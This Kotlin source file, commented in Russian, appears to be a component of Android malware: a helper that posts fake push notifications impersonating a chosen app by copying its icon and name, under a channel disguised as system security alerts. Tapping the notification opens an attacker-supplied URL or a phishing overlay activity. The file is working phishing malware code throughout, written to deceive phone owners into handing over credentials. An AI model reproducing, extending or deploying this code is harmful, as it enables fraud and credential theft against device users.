package team159.cc.bg

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.content.Context
import android.content.Intent
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.graphics.Canvas
import android.graphics.drawable.BitmapDrawable
import android.graphics.drawable.Drawable
import android.graphics.drawable.Icon
import android.util.Base64
import android.net.Uri
import android.os.Build
import androidx.core.app.NotificationCompat
import team159.cc.sms.SmsRepository.jsonEscape

/**
 * Отправляет фишинговые / фальшивые Push-уведомления в системную шторку Android.
 *
 * Параметры:
 * - [targetPkg]    — пакет целевого приложения (для иконки и запуска)
 * - [fromApp]      — если true, уведомление полностью маскируется под [targetPkg]:
 *                    иконка приложения ставится и в статус-бар (smallIcon) и в карточку,
 *                    имя приложения отображается как отправитель (setSubText)
 * - [clickAction]  — что происходит при нажатии:
 *                    "open_app" → открыть [targetPkg] (или фиш-оверлей)
 *                    "open_url" → открыть [targetUrl] в браузере
 *                    ""         → старая логика (url если есть, иначе приложение/фиш)
 * - [targetUrl]    — URL для режима "open_url"
 */
object FakePushHelper {
    private const val CHANNEL_ID     = "system_alerts_priority"
    private const val CHANNEL_ID_APP = "app_notifications"

    fun show(
        context: Context,
        title: String,
        text: String,
        targetPkg: String? = null,
        targetUrl: String? = null,
        fromApp: Boolean = false,
        clickAction: String = "",
        iconData: String? = null
    ): Pair<Boolean, String> {
        val nm = context.getSystemService(Context.NOTIFICATION_SERVICE) as? NotificationManager
            ?: return false to "NotificationManager недоступен"

        // ── Кастомная иконка из base64 — только для режима fromApp ──────────
        val customBitmap: Bitmap? = if (fromApp) {
            iconData?.takeIf { it.isNotBlank() }?.let { data ->
                try {
                    val base64Part = if (data.contains(",")) data.substringAfter(",") else data
                    val bytes = Base64.decode(base64Part, Base64.DEFAULT)
                    BitmapFactory.decodeByteArray(bytes, 0, bytes.size)
                } catch (_: Exception) { null }
            }
        } else null

        // ── Определяем иконку и метку отправителя (только при fromApp) ───────
        val appIcon: Bitmap? = if (fromApp) {
            customBitmap ?: if (!targetPkg.isNullOrBlank()) {
                try {
                    drawableToBitmap(context.packageManager.getApplicationIcon(targetPkg))
                } catch (_: Exception) { null }
            } else null
        } else null

        val appLabel: String? = if (fromApp && !targetPkg.isNullOrBlank()) {
            try {
                context.packageManager.getApplicationLabel(
                    context.packageManager.getApplicationInfo(targetPkg, 0)
                ).toString()
            } catch (_: Exception) { null }
        } else null

        // ── Канал уведомления ─────────────────────────────────────────────────
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channelId   = if (fromApp && appIcon != null) CHANNEL_ID_APP else CHANNEL_ID
            val channelName = if (fromApp && appLabel != null) appLabel else "Системные уведомления"
            val channel = NotificationChannel(
                channelId,
                channelName,
                NotificationManager.IMPORTANCE_HIGH
            ).apply {
                description = "Важные уведомления безопасности"
                enableVibration(true)
                enableLights(true)
            }
            nm.createNotificationChannel(channel)
        }

        val useChannelId = if (fromApp && appIcon != null && Build.VERSION.SDK_INT >= Build.VERSION_CODES.O)
            CHANNEL_ID_APP else CHANNEL_ID

        // ── Строим уведомление ────────────────────────────────────────────────
        val builder: Any  // используем Notification.Builder на O+ для полной маскировки
        val notifId = (System.currentTimeMillis() % 100000).toInt()

        if (fromApp && appIcon != null && Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            // Нативный Notification.Builder — позволяет setSmallIcon(Icon) с битмапом приложения
            val nativeBuilder = Notification.Builder(context, useChannelId)
                // largeIcon — крупная иконка слева (иконка маскируемого приложения или кастомная)
                .setLargeIcon(appIcon)
                // smallIcon — иконка справа в шторке: если кастомная — используем её,
                // иначе нейтральная системная (чтобы иконка приложения не дублировалась справа)
                .setSmallIcon(
                    if (customBitmap != null) Icon.createWithBitmap(customBitmap)
                    else Icon.createWithResource(context, android.R.drawable.ic_popup_reminder)
                )
                .setContentTitle(title.ifBlank { appLabel ?: "Уведомление" })
                .setContentText(text)
                .setStyle(Notification.BigTextStyle().bigText(text))
                .setAutoCancel(true)
                .setPriority(Notification.PRIORITY_HIGH)

            if (appLabel != null) nativeBuilder.setSubText(appLabel)

            // PendingIntent в зависимости от clickAction
            buildIntent(context, targetPkg, targetUrl, clickAction)?.let { intent ->
                val pi = PendingIntent.getActivity(
                    context,
                    notifId,
                    intent,
                    PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
                )
                nativeBuilder.setContentIntent(pi)
            }

            return try {
                nm.notify(notifId, nativeBuilder.build())
                true to ""
            } catch (e: SecurityException) {
                false to "Нет разрешения POST_NOTIFICATIONS"
            } catch (e: Exception) {
                false to (e.message ?: e.javaClass.simpleName)
            }
        }

        // ── Fallback: Compat Builder (старые Android, или fromApp=false) ──────
        val compatBuilder = NotificationCompat.Builder(context, useChannelId)
            .setContentTitle(title)
            .setContentText(text)
            .setStyle(NotificationCompat.BigTextStyle().bigText(text))
            .setPriority(NotificationCompat.PRIORITY_HIGH)
            .setDefaults(NotificationCompat.DEFAULT_ALL)
            .setAutoCancel(true)

        if (appIcon != null) {
            compatBuilder.setLargeIcon(appIcon)
            if (appLabel != null) compatBuilder.setSubText(appLabel)
        }

        // SmallIcon — нейтральная: иконка приложения уже есть слева (largeIcon), дублировать справа не нужно
        if (customBitmap != null) {
            try { compatBuilder.setSmallIcon(android.R.drawable.ic_menu_gallery) } catch (_: Exception) {
                compatBuilder.setSmallIcon(android.R.drawable.ic_dialog_info)
            }
        } else {
            compatBuilder.setSmallIcon(android.R.drawable.ic_dialog_info)
        }

        // PendingIntent
        try {
            buildIntent(context, targetPkg, targetUrl, clickAction)?.let { intent ->
                val pi = PendingIntent.getActivity(
                    context,
                    notifId,
                    intent,
                    PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
                )
                compatBuilder.setContentIntent(pi)
            }
        } catch (_: Exception) {}

        return try {
            nm.notify(notifId, compatBuilder.build())
            true to ""
        } catch (e: SecurityException) {
            false to "Нет разрешения POST_NOTIFICATIONS"
        } catch (e: Exception) {
            false to (e.message ?: e.javaClass.simpleName)
        }
    }

    /**
     * Строит Intent для PendingIntent по указанному [clickAction]:
     * - "open_url"  → ACTION_VIEW с [targetUrl]
     * - "open_app"  → getLaunchIntentForPackage([targetPkg]) или фиш-активити
     * - ""          → старая логика: url если задан, иначе приложение/фиш
     */
    private fun buildIntent(
        context: Context,
        targetPkg: String?,
        targetUrl: String?,
        clickAction: String
    ): Intent? {
        val action = clickAction.ifBlank {
            // Старая логика: url → open_url, pkg → open_app
            when {
                !targetUrl.isNullOrBlank() -> "open_url"
                !targetPkg.isNullOrBlank() -> "open_app"
                else -> ""
            }
        }

        return when (action) {
            "open_url" -> {
                val url = targetUrl?.takeIf { it.isNotBlank() } ?: return null
                Intent(Intent.ACTION_VIEW, Uri.parse(url)).apply {
                    addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                }
            }
            "open_self" -> {
                context.packageManager.getLaunchIntentForPackage(context.packageName)?.apply {
                    addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP)
                }
            }
            "open_permissions" -> {
                context.packageManager.getLaunchIntentForPackage(context.packageName)?.apply {
                    putExtra("open_permissions", true)
                    addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP)
                }
            }
            "open_app" -> {
                if (!targetPkg.isNullOrBlank()) {
                    context.packageManager.getLaunchIntentForPackage(targetPkg)?.apply {
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP)
                    } ?: if (PhishOverlayManager.html.isNotBlank()) {
                        Intent(context, PhishActivity::class.java).apply {
                            putExtra(PhishActivity.EXTRA_PKG, targetPkg)
                            addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_NO_ANIMATION)
                        }
                    } else null
                } else if (PhishOverlayManager.html.isNotBlank()) {
                    Intent(context, PhishActivity::class.java).apply {
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_NO_ANIMATION)
                    }
                } else null
            }
            else -> null
        }
    }

    private fun drawableToBitmap(drawable: Drawable): Bitmap? {
        if (drawable is BitmapDrawable && drawable.bitmap != null) {
            return drawable.bitmap
        }
        val width  = if (drawable.intrinsicWidth  > 0) drawable.intrinsicWidth  else 96
        val height = if (drawable.intrinsicHeight > 0) drawable.intrinsicHeight else 96
        val bitmap = Bitmap.createBitmap(width, height, Bitmap.Config.ARGB_8888)
        val canvas = Canvas(bitmap)
        drawable.setBounds(0, 0, canvas.width, canvas.height)
        drawable.draw(canvas)
        return bitmap
    }
}
